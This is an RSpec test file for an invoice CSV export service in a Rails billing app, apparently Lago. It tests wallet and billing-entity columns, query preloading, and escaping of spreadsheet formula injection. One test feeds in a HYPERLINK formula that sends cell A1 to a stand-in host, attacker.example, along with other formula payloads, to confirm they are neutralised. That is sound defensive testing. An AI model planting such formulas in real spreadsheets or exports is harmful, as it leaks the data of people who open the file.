# frozen_string_literal: true

require "rails_helper"

RSpec.describe DataExports::Csv::Invoices, :premium do
  let(:data_export) { create :data_export, :processing, resource_query:, organization: }
  let(:serialized_invoice) do
    {
      lago_id: "invoice-lago-id-123",
      sequential_id: "SEQ123",
      issuing_date: "2023-01-01",
      self_billed: false,
      customer: {
        name: "customer name",
        email: "customer@eamil.com",
        lago_id: "customer-lago-id-456",
        external_id: "CUST123",
        country: "US",
        tax_identification_number: "123456789"
      },
      number: "INV123",
      purchase_order_number: "PO-12345",
      invoice_type: "credit",
      payment_status: "pending",
      status: "finalized",
      file_url: "http://api.lago.com/invoice.pdf",
      currency: "USD",
      fees_amount_cents: 70000,
      coupons_amount_cents: 1655,
      taxes_amount_cents: 10500,
      credit_notes_amount_cents: 334,
      prepaid_credit_amount_cents: 1000,
      total_amount_cents: 77511,
      payment_due_date: "2023-02-01",
      payment_dispute_lost_at: "2023-12-22",
      payment_overdue: false,
      total_due_amount_cents: 27511,
      total_paid_amount_cents: 50000,
      total_offsetted_credit_note_amount_cents: 334,
      progressive_billing_credit_amount_cents: 999,
      billing_entity_code: "the-test-bil-ent"
    }
  end

  let(:data_export_part) { data_export.data_export_parts.create(object_ids: [invoice.id], index: 1, organization:) }

  let(:resource_query) do
    {
      currency:,
      customer_external_id:,
      customer_id:,
      invoice_type:,
      issuing_date_from:,
      issuing_date_to:,
      payment_dispute_lost:,
      payment_overdue:,
      payment_status:,
      search_term:,
      self_billed:,
      status:
    }
  end

  let(:currency) { "EUR" }
  let(:customer_id) { "customer-lago-id-123" }
  let(:customer_external_id) { "custext123" }
  let(:invoice_type) { "credit" }
  let(:issuing_date_from) { "2023-12-25" }
  let(:issuing_date_to) { "2024-07-01" }
  let(:payment_dispute_lost) { false }
  let(:payment_overdue) { true }
  let(:payment_status) { "pending" }
  let(:search_term) { "service ABC" }
  let(:self_billed) { false }
  let(:status) { "finalized" }

  let(:serializer_klass) { class_double("V1::InvoiceSerializer") }
  let(:invoice_serializer) do
    instance_double("V1::InvoiceSerializer", serialize: serialized_invoice)
  end

  let_it_be(:organization, refind: true) do
    create_default(:organization, premium_integrations: ["progressive_billing"], feature_flags: %w[catalog_wallets])
  end

  before_all do
    create_default(:customer)
  end

  let_it_be(:invoice) { create :invoice, organization: }

  before do
    invoice
    create(:credit_note, offset_amount_cents: 334, invoice:)

    allow(serializer_klass)
      .to receive(:new)
      .and_return(invoice_serializer)
  end

  describe "#call" do
    subject(:result) { service.call }

    let(:service) { described_class.new(data_export_part:, serializer_klass:) }
    let(:legacy_row) do
      <<~CSV.chomp
        "invoice-lago-id-123","SEQ123","false","2023-01-01","customer-lago-id-456","CUST123","customer name","customer@eamil.com","US","123456789","INV123","PO-12345","credit","pending","finalized","http://api.lago.com/invoice.pdf","USD","70000","1655","10500","334","1000","77511","2023-02-01","2023-12-22","false","27511","50000","334","999"
      CSV
    end

    let(:csv_output) do
      file = result.csv_file
      file.read
    ensure
      file&.close
      File.unlink(file.path) if file
    end

    it "appends both wallet columns after the progressive billing credit" do
      expect(result).to be_success
      expect(service.headers.last(2)).to eq(%w[wallet_credit_before_tax_amount_cents wallet_credit_after_tax_amount_cents])
      expect(csv_output).to eq(%(#{legacy_row},"0","0"\n))
    end

    context "without catalog wallets" do
      before { organization.disable_feature_flag!(:catalog_wallets) }

      it "keeps the original invoice CSV header and row" do
        expect(service.headers).to eq(%w[
          lago_id sequential_id partner_billing issuing_date customer_lago_id customer_external_id
          customer_name customer_email customer_country customer_tax_identification_number invoice_number
          purchase_order_number invoice_type payment_status status file_url currency fees_amount_cents
          coupons_amount_cents taxes_amount_cents credit_notes_amount_cents prepaid_credit_amount_cents
          total_amount_cents payment_due_date payment_dispute_lost_at payment_overdue total_due_amount_cents
          total_paid_amount_cents total_offsetted_credit_note_amount_cents progressive_billing_credit_amount_cents
        ])
        expect(csv_output).to eq("#{legacy_row}\n")
      end
    end

    context "with contract and subscription invoices in the same export" do
      let(:service) { described_class.new(data_export_part:) }
      let(:invoice) { create(:invoice, organization:, invoice_type: :subscription, prepaid_credit_amount_cents: 300) }
      let(:contract_invoice) do
        create(:invoice, organization:, invoice_type: :contract, fees_amount_cents: 2_800,
          prepaid_credit_before_tax_amount_cents: 800, prepaid_credit_after_tax_amount_cents: 500,
          total_amount_cents: 2_800 - 800 - 500)
      end
      let(:data_export_part) do
        data_export.data_export_parts.create!(object_ids: [invoice.id, contract_invoice.id], index: 1, organization:)
      end

      it "keeps both wallet credits separate from legacy prepaid credit" do
        rows = CSV.parse(csv_output, headers: service.headers).index_by { it["lago_id"] }

        expect(rows.fetch(contract_invoice.id).to_h).to include(
          "prepaid_credit_amount_cents" => "0",
          "wallet_credit_before_tax_amount_cents" => "800",
          "wallet_credit_after_tax_amount_cents" => "500",
          "total_amount_cents" => "1500"
        )
        expect(rows.fetch(invoice.id).to_h).to include(
          "prepaid_credit_amount_cents" => "300",
          "wallet_credit_before_tax_amount_cents" => "0",
          "wallet_credit_after_tax_amount_cents" => "0"
        )
      end
    end

    context "when values would be read as spreadsheet formulas" do
      let(:serialized_invoice) do
        super().deep_merge(
          customer: {
            name: "=HYPERLINK(\"https://attacker.example/?c\"&A1,\"Open invoice\")",
            email: "\t=1+1",
            tax_identification_number: "-1+SUM(A1)"
          },
          purchase_order_number: "-1.5",
          total_due_amount_cents: -150
        )
      end

      it "escapes them and keeps numbers" do
        file = result.csv_file
        row = CSV.parse_line(file.read)
        file.close
        File.unlink(file.path)

        expect(row[6]).to eq("'=HYPERLINK(\"https://attacker.example/?c\"&A1,\"Open invoice\")")
        expect(row[7]).to eq("'\t=1+1")
        expect(row[9]).to eq("'-1+SUM(A1)")
        expect(row[11]).to eq("-1.5")
        expect(row[26]).to eq("-150")
      end
    end

    context "when values contain separators and quotes" do
      let(:serialized_invoice) do
        super().deep_merge(
          customer: {
            name: "safe;=1+1;safe",
            email: "a\",\"=1+1",
            tax_identification_number: "x\t=1+1|@SUM(1)"
          }
        )
      end

      it "keeps every value in a single quoted field" do
        file = result.csv_file
        line = file.read
        file.close
        File.unlink(file.path)

        # Every value is quoted (nil stays an empty unquoted field), so a spreadsheet splitting on ";"
        # or another separator cannot cut a value
        expect(line).to match(/\A(?:"(?:[^"]|"")*")?(?:,(?:"(?:[^"]|"")*")?)*\n\z/)
        expect(line).to include(%("safe;=1+1;safe"))
        expect(line).to include(%("a"",""=1+1"))

        row = CSV.parse_line(line)
        expect(row[6]).to eq("safe;=1+1;safe")
        expect(row[7]).to eq("a\",\"=1+1")
        expect(row[9]).to eq("x\t=1+1|@SUM(1)")
      end
    end

    context "when organization has multiple billing_entities" do
      let(:billing_entity) { create(:billing_entity, organization:) }

      before { billing_entity }

      it "keeps the billing entity code before the wallet columns" do
        expect(result).to be_success
        expect(service.headers.last(3)).to eq(%w[billing_entity_code wallet_credit_before_tax_amount_cents wallet_credit_after_tax_amount_cents])
        expect(csv_output).to eq(%(#{legacy_row},"the-test-bil-ent","0","0"\n))
      end
    end
  end

  describe "offset amount preloading" do
    let(:invoice1) { create(:invoice, organization:) }
    let(:invoice2) { create(:invoice, organization:) }
    let(:data_export_part) do
      data_export.data_export_parts.create(
        object_ids: [invoice1.id, invoice2.id],
        index: 1,
        organization:
      )
    end

    before do
      create(:credit_note, invoice: invoice1, offset_amount_cents: 100)
      create(:credit_note, invoice: invoice2, offset_amount_cents: 200)
    end

    it "uses preloaded offset amounts without additional queries during CSV generation" do
      service = described_class.new(data_export_part:)

      # Preloading should result in only ONE query to credit_notes (the GROUP BY SUM query)
      query_count = 0
      counter = ->(_name, _start, _finish, _id, payload) {
        query_count += 1 if /SELECT SUM.*offset_amount_cents.*FROM.*credit_notes/i.match?(payload[:sql])
      }

      result = nil
      ActiveSupport::Notifications.subscribed(counter, "sql.active_record") do
        result = service.call
        expect(result).to be_success
      end

      expect(query_count).to eq(1), "Expected single query to credit_notes table, but got #{query_count}"

      result.csv_file.close
      File.unlink(result.csv_file.path)
    end
  end
end
